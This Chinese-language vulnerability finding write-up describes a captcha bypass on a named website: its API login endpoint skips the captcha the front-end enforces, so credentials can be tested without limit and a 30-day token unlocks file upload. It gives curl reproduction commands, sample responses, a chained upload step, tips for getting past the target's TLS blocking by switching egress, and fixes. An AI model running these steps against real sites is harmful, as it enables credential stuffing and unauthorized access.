# 同一站点两套登录面：前台强验证码，API 完全不校验 → 无限速凭据验证 + 30 天上传 token

实例：https://zheyke.com（API: /api/user/login；前台: /user/login）
来源：task#244 / finding_id=3324（verified / confirmed / medium）

## 1. 形态

| 面 | 路径 | 验证码 | 结果 |
|---|---|---|---|
| 前台 | `POST /user/login`（form: account/password/captcha） | **强制** | 错误 captcha → 302 `/login.html` |
| API | `POST /api/user/login`（form: account/password，**无 captcha 字段**） | **完全不校验** | 200 + JSON token |

即：前端做了人机校验，后端另开了一个没有校验的入口 —— 防护只存在于 UI 层。

## 2. 复现（三步）

```bash
H='https://<target>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

# ① 前台面：带错误 captcha → 302 /login.html（证明前台真有闸门）
curl -sk --no-alpn -A "$UA" -i -X POST "$H/user/login" \
  -H 'X-Requested-With: XMLHttpRequest' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'account=<acc>&password=<pwd>&captcha=xxxx' | head -5

# ② API 面：同一组凭据、不带任何 captcha 字段 → 200 + token
curl -sk --no-alpn -A "$UA" -X POST "$H/api/user/login" \
  -H 'X-Requested-With: XMLHttpRequest' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'account=<acc>&password=<pwd>'
```

实测响应：
```json
{"code":1,"msg":"登录成功","data":{"userinfo":{"id":458,"username":"<user>"},
 "token":"<uuid>","expires_in":2592000}}
```
`expires_in=2592000` = **30 天**。

## 3. 链式后果：token 直接解锁上传面

```bash
curl -sk --no-alpn -A "$UA" -X POST "$H/index/ajax/upload" \
  -H 'X-Requested-With: XMLHttpRequest' -H "token: <uuid>" \
  -F 'file=@1x1.png'
# → {"code":1,"msg":"上传成功","data":{"url":"/uploads/20261113/<md5>.png"}}
```
即「无验证码的无限速登录」→「30 天上载鉴权」串成一条通道：一旦口令命中，攻击者可长期持有上传能力（存储型内容/鱼叉素材）。

## 4. 判据

1. 前台带错 captcha → 302 跳登录页（闸门存在）；
2. **同组凭据**不带 captcha 打 API → 200 + token（闸门缺失）；
3. 错误口令打 API → 明确的失败码（不是 200 假成功）；
4. token 能调业务接口（`/index/ajax/upload` 200）⇒ token 是真凭据。

## 5. 失败/降级原因

| 现象 | 原因 |
|---|---|
| API 也要求 captcha | 已修复；或需要 header 传 captcha（看前端 bundle 的请求构造） |
| 间歇 000 / TLS 失败 | 目标对出口有间歇 TLS 阻断 → `--no-alpn` + 多次重试，或换出口 |
| 200 但 code≠1 | 口令错；先确认账号可用 |
| token 调上传 401 | token 有额外绑定（UA/IP/设备头），需按前端请求完整复刻 |

## 6. 影响与修复

- 验证码被完全绕过 ⇒ 无成本在线凭据验证（配合弱口令/撞库）；成功后拿到 30 天上传 token。
- 修复：所有登录入口统一走同一校验中间件（不要只在 UI 层加验证码）；API 侧加验证码/风控/失败计数与锁定；
  缩短 token 有效期并绑定设备指纹；上传接口按用户角色单独鉴权。